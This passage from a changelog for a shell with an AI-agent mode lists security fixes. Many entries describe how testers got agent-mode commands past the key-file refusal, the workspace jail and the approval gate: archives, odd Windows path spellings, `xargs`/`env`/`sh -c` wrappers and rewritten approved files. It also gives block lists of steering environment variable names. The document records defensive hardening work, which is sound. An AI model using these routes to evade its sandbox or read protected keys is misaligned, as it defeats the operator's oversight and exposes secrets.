  yields 48 bytes or more; lz4's legacy frame, snappy's framed format, `pack`,
  old gzip, LZH, SZDD, KWAJ, LZFSE, WIM, SquashFS, XAR, ARJ and LHA are opaque
  and refused; raw LZMA/LZMA2, raw Brotli, raw snappy and a deflate stream at
  an offset carry no header and are not recognised (documented in AGENTS.md,
  with uuencode, base85, quoted-printable and yEnc, which are not decoded).
  One table (`opaque_compressed_format_of`) now serves the key gate and the
  upload scanner.
- **Fixed (CI: round 84a `high9`):** a member the shell cannot decode or read
  (an opaque format, a zip method other than stored or deflated, headers that
  do not parse) is its own verdict, `OpaqueMember`, E_POLICY_DENY with the
  opaque wording; E_BUDGET_EXCEEDED is kept for an archive past the scan's
  bounds or the deadline. The message names what the archive is and the hint
  only the route that works for it.
- **Fixed (D-M3: `.deb` and cpio):** `tar_extract` reads `ar`
  archives (GNU, BSD and long-name tables) and cpio (`newc`, `crc`, `odc`)
  under the jail, budget and entry checks of a tar; link and device entries
  are skipped with a note. (Corrected in round 106b: `tar_list` did not read
  them in this round; it does since round 106b. In agent mode one link entry
  refused the whole archive.)
- **Fixed (D-M2, D-L1, D-L2, D-L3, D-L6: redaction):** one declaration grammar
  (modifiers, a type before or after the name, generics, `?`, `|`, `&'static`,
  C#'s `{ get; set; }`, `=` or `:=`, the value on the line or the next) hides
  the literal of Go, C#, Java, Rust, TypeScript, Kotlin, Swift and Python
  declarations, and a type annotation with no value hides nothing; keyword
  forms (`define('NAME', '...')`, `ConvertTo-SecureString "..."`,
  `${NAME:default}`, SQL `PASSWORD '...'` and `IDENTIFIED BY '...'`) and the
  `.netrc`, `.pgpass` and `user:secret` formats are read by position (the
  last two by line shape, removed in round 106a: see there). A schema
  of a secret field (OpenAPI, JSON Schema), a reference (`secretKeyRef`), a
  date column (`password_changed_at`) and a statement after `password;` print
  as written. `password= abcdefgh=xyz...`, `api_key := ...`, `token=&&...`,
  `totp_seed` and `.env` `bearer=` are hidden; TypeScript's non-null `!` after
  a path is code.
- **Fixed (S-L4):** `KSH_ENV`, the TeX search paths (`*INPUTS`, `*FONTS`,
  `TEXMF*`, `KPATHSEA_*`, `SELFAUTO*`, `shell_escape`, `openout_any`) and the
  program names TeX, BibTeX and the SQL clients read (`PDFLATEX`, `BIBTEX`,
  `SQLPLUS`, `SQLPATH`, `PSQL`, ...) are steering names.
- **Fixed (S-L7, D-L4: scan cost):** a run of base64 joined across separators
  ends at a gap of more than 192 bytes, so a file of escaped line breaks is
  scanned in linear time (2.3 MB of `\n` took minutes in agent mode). (The
  10-second verdict cache this round added was removed in round 106a.)
- **Fixed (D-L5):** the opaque refusal says its reason once, and
  `web_rest_api(method, url, null, headers)` sends no body.

### Added: private secret entry

- `secret_read(prompt?, options?)` (also `input.secret`) reads a password, token or key with nothing echoed. At a terminal it reads the terminal device itself (`/dev/tty` with termios on Unix, `CONIN$` with the console mode on Windows), in-process, never through the line editor or a child program; a guard restores the terminal on return, on an error, on a panic, on Ctrl-C (which cancels with `E_NO_UI` and `cancelled: true`) and on SIGINT, SIGTERM, SIGHUP or a console control event. Backspace and Ctrl-U edit, paste works, and escape sequences (arrows, bracketed-paste markers) are not kept as text. Options: `confirm` (ask twice, `Again: `), `mask` (one character shown per character typed; none by default, since a mask shows the length) and `allow_empty`. Without a terminal one line is read from stdin, never echoed, within `--timeout`; a closed stdin is `E_NO_UI`, and so is every call in agent mode.
- Every answer is registered for the process (`Zeroizing`, at most 4096) and shown as `[REDACTED]` on every display and persistence path, in every mode, the human printer and `IRONSHELL_REDACT=off` included: results of `-c`, a script and the REPL, `print`, `dbg`, error messages and hints, `--deterministic` JSON, AECON, `--budget` pages, `@handle` previews and the handle files in the session directory, the audit log, the journal (a file that held one is kept on disk as an irreversible step, without its contents), `IRONSHELL_RECORD`, the TUI's panes and export, `ish -b` stdout and stderr, `--explain`, and every prompt sent to an AI provider. One of 6 or more characters is also replaced inside longer text; one of 4 or 5 where it stands alone as a word; one of 1 to 3 only where a value equals it or it is a whole line of output, so a one-character answer does not hide every `1` a script prints. `secret_forget(value)` and `secret_clear()` remove them.
- `input_read_password` uses the same reader and registers its answer: no `stty` or PowerShell child, and Ctrl-C no longer leaves echo off. `ish -b`'s `read -s` reads hidden from the terminal with the same reader, and registers the value it assigns (from a pipe too, never echoed).
- The REPL saves a line that holds a registered secret with the secret replaced, and no longer saves a line typed with a leading space (`history.ignore_space`, on by default, was checked after the line was trimmed, so it never applied).
- Not covered: the terminal driver's own line buffer, a transformed copy of a secret (base64, reversed, split, hashed), and what a program the secret is given to does with it.

### Shell language (round 102c)

- **Security (`ish -b`, agent mode):**
  - S-M4: file names a command line composes were neither judged nor bound. One walk (`composed_commands`, which `wrapper_chain` now uses too) gives each command a line runs its directory and its words as the program gets them: `env -C DIR` / `--chdir`, `sudo -D`, `git -C`, `make -C`, `tar -C` set the directory the words are read from (`env -C sub od ../k.der`); `xargs -I R`, `-i`, `--replace` fill the template from the input the run holds (a pipe from an earlier stage, a `<` file, `-a FILE`); `sh -c` (and `bash`, `dash`, `zsh`, `ksh`) is read as a script, with its prefix, exported and `env` variables, positional arguments and `cd` expanded (`X=k.der sh -c 'od $X'`); list files (`tar -T`/`--files-from`, `rsync --files-from`, `zip -@`, `cpio -o`, `7z @list`) are read and each name is judged; and a `file:` URL in any case (`file:///C:/x`, `FILE://localhost/x`, percent escapes) is judged as the local path it names. Each such name is refused when it holds a key (E_POLICY_DENY) and bound by its content when it exists, so a rewritten `p.py` after `echo p | xargs -I@ python @.py` was approved needs a new approval. A line that composes more than 128 commands is refused.
  - S-L5: `--explain -b` follows the same walk and knows the values the script gives (`x=k.der; od $x`, `export`, `$PWD`, and the output of `echo`, `printf` and `cat FILE` piped into `xargs`), so it says `deny` where the run does; a script outside the subset is `deny` when the `sh` fallback is off (`command od k.der`, `exec od k.der`: the run refuses the whole script), not `unknown`.
  - S-L6: a script run as a command no longer sees the operator's approvals: they reach its child shell as `IRONSHELL_SCRIPT_APPROVALS`, which that shell takes out of its environment before anything runs, and `$IRONSHELL_APPROVE` expands to nothing in agent mode.
- **Fixed (`ish -b`):**
  - B-M1: in human mode a `< file` given to a program or to a script run as a command arrived as a pipe, so `sh -c 'head -n1; cat' < f` lost the rest of the file. It is given a regular file holding the rest, whose offset the shell takes back, in both modes.
  - B-M2: `prog >f 2>>f` lost or moved a line now and then on Windows: the two streams came through two pipes. A program of the MSYS runtime is now started by that runtime's `sh`, which opens the `>>` file itself with O_APPEND, so the program writes through both descriptors as under bash (50 of 50 runs give `1 333 4`). A native Windows program still goes through the two pipes.
  - B-L1: `grep -m N >/dev/null` with N of 2 or more stops at the first match, as GNU's does for output to the null device, and leaves the input where its read stopped (`{ grep -m5 7 >/dev/null; wc -l; } < f` is 0 for a short file).
  - B-L2: file names in `cat`, `wc`, `cut`, `uniq`, `sort`, `head`, `tail`, `ls`, `rm`, `rmdir`, `touch` and `tee` messages are quoted as coreutils' shell-escape style does (`"it's"`, `'a=b'`, `':c'`, `'a'$'\n''b'`; `a]` and `+x` bare); `grep` names a file as it is.
  - B-L3: `printf` writes each `invalid number` complaint after the output before it (`printf '%d\n' 5 x 2>&1` is `5`, the complaint, `0`).
  - B-L4: an empty argument for a `*` width or precision is 0, status 0 (`printf '%*d|' '' 5`).

### Security (round 102a)

- **Fixed (S-H1, S-M1: a protected file's bytes through a container):** one
  byte gate judges every file whose bytes are read, copied, compressed,
  encrypted or archived. Compressed data the shell cannot decode (xz, bzip2,
  zstd and its skippable frames, 7z, RAR, lz4, lzip, lzop, `compress`, CAB,
  RPM) is unjudged wherever it appears: a top-level file is E_POLICY_DENY as
  before, and a member of a tar, zip, gzip, cpio or ar makes the container
  unjudged (E_BUDGET_EXCEEDED); `tar_create`, `zip_create`, `zip_add`,
  `gzip_compress` and `file.copy` of such a file are refused with their own
  wording, not "holds a private key", and `--explain` says `deny`. A DER
  private key is found at any offset of a file or member (a linear scan that
  reads the deadline). A zip is found by its end-of-central-directory record
  wherever it lies (a self-extracting `.exe`, an executable JAR), its local
  headers are walked too (a member the directory does not name, or a zip with
  no directory), and a member marked encrypted is judged as stored and as
  deflated data when it reads as such. Every tar entry that carries data is
  judged whatever its type flag (`1`, `7`, `x`, `L` and the rest); cpio
  (`newc`, `crc`, `odc`) and `ar` archives are opened as containers. Listing,
  hashing and extracting stay allowed (`tar_extract`, `zip_extract`,
  `gzip_decompress`, and `xz_decompress`, `bzip2_decompress` and
  `zstd_decompress` for the opaque formats).
- **Fixed (D-M1):** a key scan the run's deadline stopped is its own kind,
  E_BUDGET_EXCEEDED naming the deadline, everywhere: an edit, a copy or an
  archive of such a file was refused as "holds a private key".
- **Fixed (D-M2):** a plain gzip stream (one log, not an archive) is scanned
  as it is decoded, up to 256 MiB expanded, so a `.gz` log of 64 to 256 MiB is
  read in agent mode; archives keep the 64 MiB, 10,000-member, 4-level bounds.
  The refusal of an unjudged file names `gzip_decompress` for a plain `.gz`.
- **Fixed (S-M2, S-M3: existence oracles outside the workspace):** the jail
  decides first, on the text: the trailing-separator refusal (`../x/f/`) no
  longer probes a path outside the read jail, and `csv_columns` takes one line
  as a path (refused outside the workspace whether a file, a folder or nothing
  is there) and a line break as text. A differential test calls every builtin
  with a path parameter through the agent API, and every `ish -b` tool, with
  every outside spelling of a file, a folder and nothing, and finds the same
  code, message and hint.
- **Fixed (S-M5, Windows):** a name is also judged as a program that takes
  its command line in the ANSI code page reads it (`WideCharToMultiByte` with
  best fit: `kk．der` is `kk.der`, `∕` and `＼` are separators): the read jail
  judges both readings, a key file reached by the ANSI reading is refused, and
  in agent mode a program word whose ANSI reading names an existing file that
  its Unicode reading does not is refused before approval (E_POLICY_DENY).
- **Fixed (D-H1, regression of 100a, and D-L4):** a secret value that holds
  `=` (base64 padding, a Fernet key) after `name = ` is redacted again: a token
  after a blank before `=` is never read as the next field, and a name with a
  secret's shape is a value. An empty value ends only at a real next field
  after `&`, `;`, `|` or white space (`password=|role=admin` prints as it is).
- **Fixed (D-M3):** typed and prefixed declarations with the value on the next
  line are redacted (`const API_TOKEN: string =`, `val token: String =`,
  generics and `?`, C#/Objective-C `@"..."`, Kotlin and Python triple quotes,
  Clojure `(def name "...")`, also on one line).
- **Fixed (D-L1):** a lone value on the deeper line after `name:` is judged as
  the same line would judge it: a number under a setting name, code
  (`process.env.API_KEY`, `os.environ.get(...)`, `var.db_password`) and a
  setting's URL are shown. `var`, `local` and `module` are code roots.
- **Fixed (S-L2):** the base64 DER scan reads the deadline every 1,024
  candidates, so an escaped-`\n` text stops near `--timeout` (still failing
  closed).
- **Fixed (S-L3):** `VK_*`, `LIBGL_*`, `__EGL_*`, `GCE_METADATA_*`, `WINE*`,
  `COVERAGE_PROCESS_START`, `DJANGO_SETTINGS_MODULE`, `FLASK_APP`,
  `GDK_PIXBUF_MODULE_FILE`, `GDK_PIXBUF_MODULEDIR`, `RESTIC_REPOSITORY`,
  `RESTIC_REPOSITORY_FILE`, `ANT_HOME`, `ANT_ARGS`, `CLINK_PATH`,
  `PYENV_VERSION`, `M4PATH`, `PREFIX`, `DESTDIR`, `EXECIGNORE`, `HOSTFILE`,
  `GVIMINIT`, `SCREENDIR`, `PSQL_HISTORY`, `NSS_DB_DIR`, `CURL_SSL_BACKEND`,
  `ConEmuDir`, `POSH_THEME`, `RLWRAP_HOME`, `GNUPG_HOME`, `BERRY_BIN_FOLDER`,
  `INFOPATH`, `ARM_*` and `RCLONE_*` are steering names. Of the 44 names the
  tester found settable, ten that hold shell state or output settings stay
  settable: `PWD`, `OLDPWD`, `COLUMNS`, `LINES`, `TIMEFORMAT`, `FIGNORE`,
  `FUNCNEST`, `POSIXLY_CORRECT`, `PERL_UNICODE` and `PERL_READLINE_NOWARN`.
- **Fixed (S-L4):** `web_get`, `curl`, `web_sitemap`, `web_robots_txt` and the
  other web builtins refuse a `gopher:`, `ftp:`, `dict:`, `file:` or other
  non-web URL with E_BAD_ARG before the approval gate.
- **Fixed (D-L5):** the not-found hint says "entities", not "entitys".
- **Fixed (D-L2):** `ish -c` or a script started outside the workspace that
  `IRONSHELL_WORKSPACE` names starts in it, as with `--workspace`: `cd("g8")`
  went to the workspace's `g8` while `head("x")` read the working
  directory's `x`, and the hint named the working directory.
- **Not fixed (D-L3):** agent-mode `tar_extract` is still several times
  slower than human mode; the cost is per member (the protected-path and
  landing checks of the jail, and one journal record per member), and
  memoizing the landing check alone did not change it measurably.

### Shell language (round 100c)

- **Security (`ish -b`, agent mode):**
  - S-M2: the `xargs` binding was lost behind `env` (`echo p.py | env xargs python`, `env -- xargs`, `env A=1 xargs`, `nice env xargs`, `env xargs -a names python`: a rewritten `p.py` ran on the old token). One walk (`wrapper_chain`) now follows every wrapper (`env` past its options, `-S STRING` and `NAME=value` words, each of `COMMAND_WRAPPERS`, a wrapper script on PATH, `start "title"`, `flock -c`, `parallel :::`, nested), and every per-program rule applies to each command it reaches: the `xargs` input binding, the key check of the words (also the words of `env -S "od k.der"`), the walk of a directory given to a program that reads it whole (`env tar cf - kd`), and, new, the key check of the names `xargs` reads as the words of the program it runs (`echo k.der | env xargs od`, `echo kd | xargs tar cf -` are E_POLICY_DENY; they asked for approval). `--explain -b` follows the same walk.
  - S-L4: `IRONSHELL_PARENT_STDIN` is honoured only in the form the parent shell writes: `file:PATH:SHA256` or `stream:PATH:SHA256`, naming a temporary file of the parent's (`ish-stdin-*` in the temporary folder, not a link) whose content has that hash; `file` also needs the shell's standard input to be that very file, `stream` a pipe (the words are in the file). An operator's `stream:X` no longer makes the top-level shell bind a program's input by `X`.
  - The operator's `IRONSHELL_APPROVE` is passed to the child `ish -b` that runs a script as a command (`sh FILE`, `./FILE`), and to no other program, so an approved program in a script runs; it asked for the same token forever, as the child had the variable stripped.
- **Fixed (`ish -b`):**
  - B-M1: at the top level an in-process `head -n N`, `sed Nq`, `grep -m N` took the shell's whole standard input (`ish -b -c 'head -n1; cat' < f` printed one line, and the parent lost its offset). A regular file is now left just after what the tool used (`grep -q` excepted, as in GNU), and a pipe is read in GNU's blocks (`head -n` 8 KiB, `head -c N` exactly N bytes, `sed` 4 KiB, `grep` 64 KiB), so a program after it gets the rest.
  - `head -n 0`, `head -c 0` (and `grep -m 0`, as before) read nothing of standard input, as GNU's do: `printf 'a\n' | { head -n 0; cat; }` prints `a`, and `env yes | head -n 0` and `env yes | head -c 0` end at once (`head -c 0` waited for the program and failed with E_BUDGET_EXCEEDED).
  - B-L3: a stopping reader in a group or loop fed by a pipe took all of it; it takes GNU's blocks (`seq 1 5000 | { read a; head -n1; wc -l; }` is `2 3140`).
  - B-M2: `mktemp -p ""`, `-p "$UNSET"` and `--tmpdir=` used the root of the drive; an empty directory is none, as in GNU (`$TMPDIR`, else the temporary directory).
  - `x=$(cat)` read nothing of the shell's own standard input; `$( )` and backticks now read it (`input=$(cat)`), a program in them inherits it, and every read ends at `--timeout`.
  - B-L1: the unquoted text of a `${x:-word}`/`${x:+word}` operand is split by IFS, not at its own blanks (`IFS=:; printf '[%s]' ${u:-x y}` is `[x y]`; `${u:-a:b}` is two fields, the documented difference gone).
  - B-L2: a later prefix value's `$( )` runs its program with the earlier prefix assignments exported (`A=1 B=$(sh -c 'echo $A') cmd`).
  - B-L4: `mkdir`, `mktemp`, `find`, `tr` and `timeout` (also `timeout -v`) quote names as GNU's `quote()` does, `‘x’` (ASCII in the C locale); `mkdir -p a.txt/x` says `cannot create directory ‘a.txt’: Not a directory`.
  - CI: `tests/round96c_posix.rs` streamed 100,000 random bytes, which redaction could read as a secret (99,998 on macOS); it uses `/dev/zero`.
  - Not changed: a script run as a command that holds an endless program (`yes | sh s.sh | head -2` with `env cat` in `s.sh`) still holds that program's output until the memory cap (E_BUDGET_EXCEEDED), in both modes.

### Security (round 100a)

- **Fixed (Windows path spellings, S-H1 and S-M1):** one function,
  `safety::canonical_local_path`, now reads every Windows spelling of a path
  (`\\?\`, `\\.\`, `//?/`, `//./`, the NT prefix `\??\` in any mix of
  separators and nested, `UNC\`, `GLOBALROOT`, `Volume{...}`, a bare `C:`
  after a prefix, the unnamed stream `::$DATA`, and the trailing dots and
  spaces Win32 drops after `\\.\`) as a local path or as a share or device. The
  read and write jails, the key-file refusal for reads, edits and transforms,
  the approval file binding, `--explain` and the program words of `ish -b` all
  use it. A share or device is E_POLICY_DENY in agent mode, decided from the
  text alone, before any file system or network access; `\??\C:\ws\k.der` was
  read, and `\??\UNC\host\s` was not judged as a share.
- **Fixed (a key inside a container, S-H2):** the protected-file test looks
  inside tar archives, zip archives (stored and deflated members) and gzip
  streams, nested up to 4 levels, within 64 MiB read and expanded and 10,000
  members, so `cat`, `tr`, `cut`, `sed` and `<` of `k.tar`, `k.zip`,
  `k.der.gz` or a `.tar.gz` inside a `.zip` are refused as the key is. An
  ordinary archive is read as before. A container that cannot be judged
  within those bounds (over 64 MiB, expanding past it, over 10,000 members,
  deeper than 4 levels, past the deadline, or a member in a compression
  method the shell cannot read) fails closed in agent mode: reading,
  copying, compressing, encrypting or archiving it, or naming it to a
  program, is E_BUDGET_EXCEEDED naming the bounds (as the upload scan
  reports them); listing, `fs_stat`, hashing
  and `tar_extract`/`zip_extract` stay allowed, and `--explain` agrees. Data compressed with xz, zstd, bzip2,
  7z, lz4, RAR, lzip, lzop or `compress`, which the shell cannot decompress to
  judge, is not printed in agent mode (E_POLICY_DENY, with a hint to
  decompress it first); listing, `wc` and hashing still work.
- **Fixed (the key scan was super-linear and ignored `--timeout`, S-H3):** a
  YAML line of quoted words (the parsed JWK reading), a line of PEM markers
  and a run of unclosed braces before JWK markers each made the scan
  quadratic: 4 MB took minutes. Every view is now linear (a 4 MB adversarial
  text takes at most a few seconds in a release build), the deadline is
  checked inside the scan loops, and a scan the deadline stops counts as a
  key: the read is refused with E_BUDGET_EXCEEDED, never printed.
- **Fixed (the glob refusal answered outside the workspace, S-M3, D-L7):** the
  jail judges a path, as written and normalized, before any check of whether
  it exists, so `head("../x/canary.txt/[x]/..")` and the same with a missing
  name both give E_OUTSIDE_WORKSPACE. A name Windows cannot hold (`kk.de?`)
  is no longer judged as outside the workspace (S-L3).
- **Fixed (D-H1, regression from 98a):** a secret value on the line after an
  empty `NAME =` (prettier's line break after `=`, `apiKey :=` then a quoted
  value, pretty JSON with the value on the next line) is redacted again. The
  next line is taken as the value only when it continues it: a quoted
  literal, a line indented deeper than the name, a lone word with a
  secret's shape, or after a `\`
  continuation (`.properties`) or an opening `(` (D-L6); never a new
  `key=`/`key:` line, a `[section]`, an `export`, a comment or a blank line.
- **Fixed (D-M2):** an empty value no longer takes the next field of its line:
  `?token=&page=2`, `user=bob password= role=admin`,
  `Password=;Pooling=true` and `level=info token= msg=x` print as written.
- **Fixed (D-M1):** an SNMPv2c GetRequest or GetNextRequest was read as an EC
  private key. The SEC1 rule is exact: version 1, an OCTET STRING of a curve's
  private-key size (14 to 72 bytes), an optional `[0]` that holds an OBJECT
  IDENTIFIER or ECParameters, and an optional `[1]` that holds a BIT STRING.
- **LOWs:** S-L1, more steering names are refused (`RAKULIB`, `LDSHARED`,
  `WINEPATH`, `DEVELOPER_DIR`, `SDKROOT`, `GRADLE_HOME`, `RYE_HOME`,
  `PIXI_HOME`, `SCOOP`, `CHOCOLATEYINSTALL`, `NIMBLE_DIR`, `OPAMSWITCH`,
  `GEMRC_PATH`, `DATABASE_URL`, `TMOUT`, and any name ending in `_LOAD_PATH`,
  `_LIB_ROOT`, `_OPTIONS`, `_OPT`, `_PREFIX`, `_REPOSITORY_URL` or
  `_INDEX_URL`); S-L2, the MCP server's banner names the working route
  `POST /mcp/v1/tools/:name/execute`, and a tool that a builtin serves
  (`wc`, `sort`, `strings`, `bat`) advertises the builtin's parameters; D-L1,
  `$env:NAME = v`, `Set-Item env:NAME v`, `ENV NAME v` and
  `SetEnvironmentVariable` show a number or setting under a setting name
  (`TOKEN_TTL 3600`), as `key = value` does; D-L2, the `source` of
  `rag_index` and `kg_relate` is a label, not a path; D-L3, a missing name
  written with brackets gets a message that names both readings; D-L4, base64
  of a key split over numbered CSV rows (`0,"MII..."`) is found. D-L5 (an
  all-empty CSV column read as text `""`) is not changed: round 20 keeps such
  a column text, since nothing in it says what type it is.

### Shell language (round 98c)

- **Security (`ish -b`, agent mode):**
  - S-H1 (regression from 96c): agent-mode `ish -b` blocked forever, before asking for approval and past `--timeout`, on any program command when its own standard input was a pipe its starter kept open (Node's `execFile`, Python's `stdin=PIPE`). The shell's own input at the top level comes from whoever started the shell, so it is no longer read or bound: a program inherits it, as before round 96. A script run as a command (`sh FILE`, `bash FILE`, `./FILE`) is given what its parent pipes into it as a regular temporary file, marked by `IRONSHELL_PARENT_STDIN` (an `IRONSHELL_` name, which an agent cannot set); the child reads that file (never blocking) and binds a program's approval to its bytes, so `echo ok | sh send.sh` approved still does not approve `cat s.env | sh send.sh`, and what the script leaves is the next command's through the shared offset. A stream that only a literal `yes` makes is passed on with the words that bind it. Every read of standard input (`read`, `cat`, `head`, `while read`, the round 96c buffer) waits no later than `--timeout`, and then ends the run with E_BUDGET_EXCEEDED (69).
  - S-M1: on Windows a program's word that starts with three or more slashes (`///tmp/x`, `////c/x`, `///proc/self/cwd/x`, `/\/x`) is one slash, as POSIX and the MSYS runtime read it, so the key check refuses it and the approval binds the file's content; a word naming a network share (`//host/share/x`, `\\host\share`, also after `=`) is refused (E_POLICY_DENY) before any lookup, also by `--explain -b`.
  - S-L7: `xargs PROG` splits its input as GNU `xargs` does (`-0`, `--null`, `-d` with escapes, quotes and backslashes, `-a FILE`, `--arg-file`, `-I`, `-E`) and binds each file named, so `printf 'p.py\0' | xargs -0 python` and `echo 'p\.py' | xargs python` need a new approval when `p.py` changes.
- **Fixed (`ish -b`):**
  - B-M3: at `--timeout`, a streamed pipeline from an in-process endless source into a program, as the script's last command (`yes | tr y n | env wc -l`, `cat /dev/zero | env wc -c`, `seq 1 1000000000000 | env wc -l`), exited 0 in about a third of runs; the run now checks the deadline when it ends and exits 69 with the E_BUDGET_EXCEEDED message (250 of 250 runs).
  - B-M2: prefix assignments are expanded left to right, each seeing the earlier ones (`A=1 B=$A sh -c 'echo $B'` prints 1; `A=x B=${A}y C=$B`), for programs and the in-process utilities; the shell's variables are back afterwards, and the agent-mode steering and value rules judge the final values (also `--explain -b`: `A=/etc/x TZ=$A prog` is `deny`).
  - B-M1: one file opened twice for writing (`>f 2>f`, `>f 2>>f`, `>>f 2>f`) gets two handles with their own offsets and append modes, as bash's two `open()`s: `{ echo err >&2; echo out; } >f 2>f` leaves `out`, `cat nofile a.txt >f 2>f` the file over the error, `cmd >f 2>>f` keeps the error after the output (it was lost for a program), and a program writes through the two handles itself (on Windows, when one appends or the program is native, its streams come through two pipes in arrival order).
  - B-L1: a command of assignments only with an input redirection (`x=$(cat) < f`, `x=$(cat) <<< w`) expands the assignment with the shell's input, as bash does; the file is still opened (a missing one is the error, status 1).
  - B-L2: a glob keeps the slashes written between its parts (`g//*.h` gives `g//B.h`).
  - B-L3: `timeout -v` (`--verbose`) writes `timeout: sending signal TERM to command 'NAME'` (or the signal `-s` names) when the time is up.
  - `read` takes a pipe a line at a time and nothing after it, as bash's does (`printf 'a\nb\n' | ish -b -c 'read x; env cat'` prints `b`); a regular file given as the shell's input is put back to just after what its commands used, before a program inherits it and when the run ends.
  - Round 96 CI (`round71c_posix` on macOS and Windows): `seq 1 20000 | awk 'NR==2{exit}'` under `pipefail` was 0 there and 141 on Linux, as the streamed `seq` raced the pipe's buffer; a `seq` of at most 10M numbers feeding a program runs first again and the program is given its output, so the status is bash's on every OS. A larger `seq` still streams.
  - Not changed: S-L5 (a pipeline whose program stage needs approval still runs its other stages, so `tee` truncates its file; the truncation is journaled and `undo` restores it), B-L5 (`tee -a` before an early reader, timing).

### Security (round 98a)

- **Fixed (SLH-DSA and BER keys were read, S-H2):** the exact DER key test of
  round 96a required the OCTET STRING of a PKCS#8 key to hold another key
  structure, so an SLH-DSA key (openssl's default output, which holds raw
  bytes) was read, and it parsed DER only, so a key written in BER was read.
  A PrivateKeyInfo or OneAsymmetricKey is now a key whatever its algorithm and
  whatever its OCTET STRING holds, and every key structure (PKCS#1, SEC1, DSA,
  PKCS#8, EncryptedPrivateKeyInfo, PKCS#12) is read in BER as well as DER:
  indefinite lengths, long-form lengths and constructed OCTET STRINGs, in a
  file, in its base64 and in a SQLite blob. Bytes after a key of 40 bytes or
  more no longer make it something else, as openssl reads such a file.
  Certificates, CSRs, public keys, CMS signatures, DigestInfo and TimeStampReq
  are still read (the data tester's 56 real artifacts in 11 text forms).
- **Fixed (base64 of a DER key in source-code literals was printed, S-H3):**
  the base64 of a key written as string literals (Java `"..." +`, Python
  implicit concatenation or a list, adjacent C or shell literals, a JavaScript
  array, one literal per line) or with each character escaped (`\x`, `\u`,
  octal, HTML entities, percent escapes) is found with the literals joined and
  the escapes decoded, for the file refusal (`cat`, `grep -r`, `rg_search`,
  `gzip_compress`, the Agent API) and for output redaction.
- **Fixed (`--explain` said `allow` where the run refused a path builtin,
  S-H4):** an Array of members given to `tar_create`, `zip_create` or
  `zip_add` is walked as a folder is, with the `{exclude}` patterns applied as
  the run applies them (computed patterns are `unknown`); a glob given to a
  builtin that does not expand one is `deny`; the files `age_decrypt` and
  `gpg_decrypt` read with no argument naming them, aliases such as `rga` and
  `rsync`, and a hard-linked file written in place are judged as the run
  judges them. A test calls every builtin with a path parameter (from
  `ish agent schema`) with a key file, an outside path, a glob, an Array, a
  folder and an Array holding it, and checks the prediction is never weaker.
- **Fixed (a glob was called "outside the workspace", S-L6):** a builtin that
  does not expand globs refuses a glob that names no file with E_BAD_ARG,
  saying so and naming `glob(...)`.
- **Fixed (an empty secret value took the next line, D-M1):** the gap after
  `=` or `:` no longer crosses a line break, so `SMTP_PASSWORD=` then
  `LOG_LEVEL=info` (or `export`, an INI `[section]`, a blank line) prints as
  written; a YAML value closed on its line (`client_secret: ''`) or followed by
  a `key: value` line does not take the deeper lines as its value.
- **Fixed (escaped text was rewritten, D-L3, D-L1, D-L2):** a JSON string
  written with `\u0022` inside JSON keeps its escapes outside the secret's
  span; `\u003c...\u003e` and `\x3c...\x3e` placeholders stay; an HTML
  value ends at its closing `&quot;` or a closing tag, and
  `password=&lt;your password&gt;` is a placeholder. (S-M2, the `\u` escapes of
  a whole file decoded, did not reproduce: the tester's `printf '%s'` had
  decoded the escapes into the file; a file that holds them keeps them.)
- **Fixed (redaction gaps, S-L2):** `pa$$word=x`, `New-Item -Path Env:\NAME
  -Value x`, `os.environ["API_TOKEN"] = "x"`, `System.setProperty("db.password",
  "x")`, the `sig` of an Azure SAS, names and separators written as HTML
  character references or percent escapes (also encoded twice), and a CSV
  table with `name` and `value` columns are redacted.
- **Fixed (steering names, S-L1):** `BAZEL_SH`, `USE_BAZEL_VERSION`,
  `BAZELISK_HOME`, `SCONSFLAGS`, `M4`, `YACC`, `LEX`, `ACLOCAL_PATH`,
  `BISON_PKGDATADIR`, `DISTCC_HOSTS`, `npm_execpath`, `npm_node_execpath`,
  `TS_NODE_COMPILER_OPTIONS`, `BABEL_ENV`, `WEBDRIVER_CHROME_DRIVER`,
  `SELENIUM_SERVER_JAR`, `OPAMROOT`, the `KOTLIN`, `SCALA`, `CLOJURE`, `LEIN`,
  `WASMTIME`, `SPARK` and `HADOOP` homes, `EMSDK`, `WASMER_DIR`,
  `MOZ_CRASHREPORTER`, `PINENTRY_USER_DATA`, `GPG_TTY` and a few kin are
  refused.
- **Changed (URL refusal wording, D-L4):** a percent-encoded `/`, `\`, `?` or
  `#` in the user info is named as such, and a backslash, white space or a
  second `@` as "in the authority (user info or host)".

### Security (round 96a)

- **Fixed (`--explain` judged a path word as written, S-H2):** `--explain -b`
  now expands each path word as the run does before it judges it: a bracket
  or `*`/`?` glob is replaced by its matches (`cat [k].der`, `cat k.de[r]`,
  `od [k].der`), and `~`, `~+`, `~-` and `~name` by the directories they name,
  also after `=` and `:` in an assignment, in a redirection (`echo x >> ~/z`)
  and in a `tee` or `rm` operand. Each match is judged by the read or write
  jail and the private-key rule, so these are `deny` where they said `allow`.
  A tilde whose value the script may change first (a `cd` before `~+` or
  `~-`, an assignment to `HOME`) is `unknown`, never `allow`. In IronShell
  code a glob in the path of `cat`, `grep` or `ls` (`cat("k*.der")`,
  `cat("[k].der")`, `cat("*.{der,pem}")`) is judged by its matches, as the run
  reads them. A test runs each case both ways and checks the prediction is
  never weaker than the run.
- **Fixed (`tool_exec("curl")` misread a one-slash URL, S-M1):** curl reads
  `http:/127.0.0.1/` (and `http:127.0.0.1/`, `Http:///h`) as a URL of that
  host, where the check took it for a path and let it reach the approval gate.
  Every URL-like word of curl (operands, `--url`, `-e` and the other options
  whose value is a URL) is read as curl reads it: a word with a scheme
  followed by a slash or backslash, or one named http or https, must be
  exactly `http://` or `https://` and a host, and anything else is
  E_POLICY_DENY before approval; a word with no scheme is judged as
  `http://` plus the word, as curl guesses. `web_*`, `http_*`, `curl()` and
  `web_download` already refused these spellings.
- **Fixed (a signature was read as a DER private key, D-M1):** the DER key
  test is now exact: a file, a base64 run or a database blob is a key only
  when its structure is one, element by element: PKCS#1 RSA (version and
  eight INTEGERs, or a multi-prime key), DSA, SEC1 EC, PKCS#8 and
  OneAsymmetricKey (an algorithm, then an OCTET STRING that holds one key
  structure), EncryptedPrivateKeyInfo with a PBES1, PBES2 or PKCS#12 PBE
  algorithm, and PKCS#12 (version 3 and a ContentInfo of data or signedData).
  A CMS SignedData or SignerInfo, a DigestInfo, an RFC 3161 TimeStampReq, a
  KeyTransRecipientInfo, a certificate and a CSR no longer match, so S/MIME
  mail, a JSON signature and a timestamp request read again. Every key form
  openssl writes is still refused (RSA, EC, Ed25519, X448, DSA, ML-DSA,
